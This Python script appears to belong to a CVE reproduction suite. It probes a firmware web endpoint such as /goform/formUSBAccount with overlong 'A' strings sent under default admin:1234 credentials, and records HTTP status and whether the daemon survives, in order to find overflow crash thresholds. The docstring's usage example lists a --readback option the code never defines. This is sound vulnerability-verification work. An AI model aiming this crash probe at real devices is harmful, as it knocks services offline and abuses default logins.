#!/usr/bin/env python3
"""Per-request trace for one (endpoint, param) pair.

cve-suite.py reports a verdict; when the verdict is negative the useful thing
is the sequence of (length, HTTP status, daemon alive) that produced it. That
distinguishes three cases the summary line collapses into one:

  * the safe length already kills the daemon   -> threshold is lower, re-measure
  * the safe length answers non-200            -> the handler bailed early, so
                                                  the length never reached the copy
  * the safe length survives but the big one
    does not kill                              -> the copy is bounded / absent

Usage:
  python3 trace-one.py --target 127.0.0.1:8099 \
      --readback 'docker exec X cat /fw/tmp/%s' --path /goform/formUSBAccount
"""
import argparse
import base64
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

sys.path.insert(0, ".")
import importlib.util as iu

spec = iu.spec_from_file_location("suite", "cve-suite.py")
suite = iu.module_from_spec(spec)
spec.loader.exec_module(suite)


class NoProxy(urllib.request.ProxyHandler):
    def __init__(self):
        super().__init__({})


OPENER = urllib.request.build_opener(NoProxy)


def post(target, path, body, timeout=25):
    req = urllib.request.Request(
        "http://%s%s" % (target, path),
        data=urllib.parse.urlencode(body).encode(), method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    req.add_header("Authorization", "Basic " +
                   base64.b64encode(b"admin:1234").decode())
    t0 = time.time()
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        return e.code, round(time.time() - t0, 2)
    except Exception:                                          # noqa: BLE001
        return 0, round(time.time() - t0, 2)


def alive(target):
    try:
        with OPENER.open("http://%s/" % target, timeout=5) as r:
            return r.status in (200, 302, 401)
    except urllib.error.HTTPError as e:
        return e.code in (200, 302, 401)
    except Exception:                                          # noqa: BLE001
        return False


def wait_up(target, secs=60):
    end = time.time() + secs
    while time.time() < end:
        if alive(target):
            return True
        time.sleep(1)
    return False


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--path", required=True)
    ap.add_argument("--params", required=True,
                    help="comma separated; each tested separately")
    ap.add_argument("--lengths", default="10,50,100,200,300,500,800,2000")
    args = ap.parse_args()

    lengths = [int(x) for x in args.lengths.split(",")]
    for p in [x for x in args.params.split(",") if x]:
        print("== %s  %s ==" % (args.path, p))
        for n in lengths:
            if not wait_up(args.target):
                print("   %5d  daemon did not return, stopping" % n)
                break
            body = dict(suite.EXTRA.get(args.path, {}))
            body[p] = "A" * n
            st, dt = post(args.target, args.path, body)
            up = alive(args.target)
            print("   %5d  http=%-4s %5.1fs  alive_after=%s"
                  % (n, st or "-", dt, up))
            if not up:
                break
        print()


if __name__ == "__main__":
    main()
